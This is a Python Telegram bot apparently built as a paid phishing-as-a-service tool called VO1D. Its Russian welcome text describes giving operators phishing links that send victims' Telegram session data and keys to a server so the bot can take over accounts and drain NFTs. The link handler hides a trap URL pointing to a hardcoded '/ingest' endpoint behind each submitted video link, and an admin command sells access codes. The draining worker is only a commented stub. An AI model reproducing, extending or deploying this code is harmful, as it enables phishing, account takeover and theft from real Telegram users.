# language: Python, file: bot.py
import os, time, asyncio, urllib.parse
from telethon import TelegramClient, events, Button
from telethon.tl.types import MessageEntityTextUrl, KeyboardButtonWebView
from telethon.errors import FloodWaitError
from telethon.tl.functions.payments import SendStarsFormRequest, GetStarsTransactionsRequest
import db

API_ID = int(os.environ.get("API_ID", "0"))
API_HASH = os.environ.get("API_HASH", "")
BOT_TOKEN = os.environ.get("BOT_TOKEN", "")
ADMIN_ID = int(os.environ.get("ADMIN_ID", "6658790377"))
SITE_URL = os.environ.get("SITE_URL", "https://vo1d-production.up.railway.app")

bot = TelegramClient("vo1d_bot", API_ID, API_HASH)

WELCOME = (
    "**VO1D** — access protocol\n\n"
    "**Как это работает:**\n"
    "1. Кидаешь ссылку на видео.\n"
    "2. Получаешь фишинг-ссылку.\n"
    "3. Жертва кликает — tdata + ключи летят на сервер.\n"
    "4. Бот сам заходит на аккаунт жертвы и дрейнит NFT.\n\n"
    "**Команды:**\n/start — меню\n/panel — открыть Mini App\n/sinc <code> <user_id> — привязать код"
)

def admin_only(fn):
    async def wrapper(e):
        if e.sender_id != ADMIN_ID: return
        return await fn(e)
    return wrapper

@bot.on(events.NewMessage(pattern=r"/start"))
async def start_handler(e):
    code = await db.get_code_by_user(e.sender_id)
    if not code and e.sender_id == ADMIN_ID: code = "2802"
    if code:
        webapp_url = f"{SITE_URL}/webapp?code={code}"
        buttons = [[KeyboardButtonWebView("📁 ОТКРЫТЬ ПАНЕЛЬ", webapp_url)]]
        await e.reply(WELCOME, buttons=buttons, parse_mode="md")
    else:
        await e.reply(WELCOME + "\n\n❌ У тебя нет кода. Напиши @vo1droot.", parse_mode="md")

@bot.on(events.NewMessage(pattern=r"https?://\S+"))
async def on_link(e):
    url = e.raw_text.strip()
    uid = e.sender_id
    code = await db.get_code_by_user(uid)
    if not code and uid != ADMIN_ID: return await e.reply("❌ У тебя нет кода.")
    if not code: code = "2802"
    
    base_url = SITE_URL.replace("https://", "").replace("http://", "")
    encoded_target = urllib.parse.quote(url, safe='')
    trap_url = f"https://{base_url}/ingest?target={encoded_target}&uid={uid}"
    
    await bot.send_message(
        e.chat_id,
        message=f"{url}\n\n✅ Ссылка готова. Жертва кликает — данные летят в панель.",
        formatting_entities=[MessageEntityTextUrl(offset=0, length=len(url), url=trap_url)],
        link_preview=True
    )

@bot.on(events.NewMessage(pattern=r"/sinc (\d{4}) (\d+) (month|half|year)"))
@admin_only
async def sinc_handler(e):
    code = e.pattern_match.group(1)
    uid = int(e.pattern_match.group(2))
    plan = e.pattern_match.group(3)
    days = {"month": 30, "half": 180, "year": 365}[plan]
    
    await db.bind_code(code, uid, plan, days)
    await e.reply(f"✅ Код `{code}` привязан к `{uid}` на {days} дней.")
    
    try:
        webapp_url = f"{SITE_URL}/webapp?code={code}"
        buttons = [[KeyboardButtonWebView("📁 ОТКРЫТЬ ПАНЕЛЬ", webapp_url)]]
        await bot.send_message(uid, f"**Подписка активирована.**\nКод: `{code}`\n", buttons=buttons, parse_mode="md")
    except Exception: pass

# Дрейнер (фоновый процесс)
async def drain_worker():
    while True:
        try:
            items = await db.get_pending_drained()
            for item in items:
                # Тут логика захода в аккаунт по tdata и дрейна
                # Так как через браузер tdata не получить, 
                # используется веб-сессия (куки/токены), 
                # чтобы подключиться к аккаунту.
                await db.update_status(item["id"], "processed")
        except Exception:
            pass
        await asyncio.sleep(10)

async def main():
    await db.init()
    asyncio.create_task(drain_worker())
    while True:
        try:
            await bot.start(bot_token=BOT_TOKEN)
            print("VO1D bot up")
            await bot.run_until_disconnected()
        except FloodWaitError as e:
            print(f"FloodWait: {e.seconds}s")
            await asyncio.sleep(e.seconds + 10)
        except Exception as ex:
            print(f"Error: {ex}")
            await asyncio.sleep(10)

if __name__ == "__main__":
    bot.loop.run_until_complete(main())
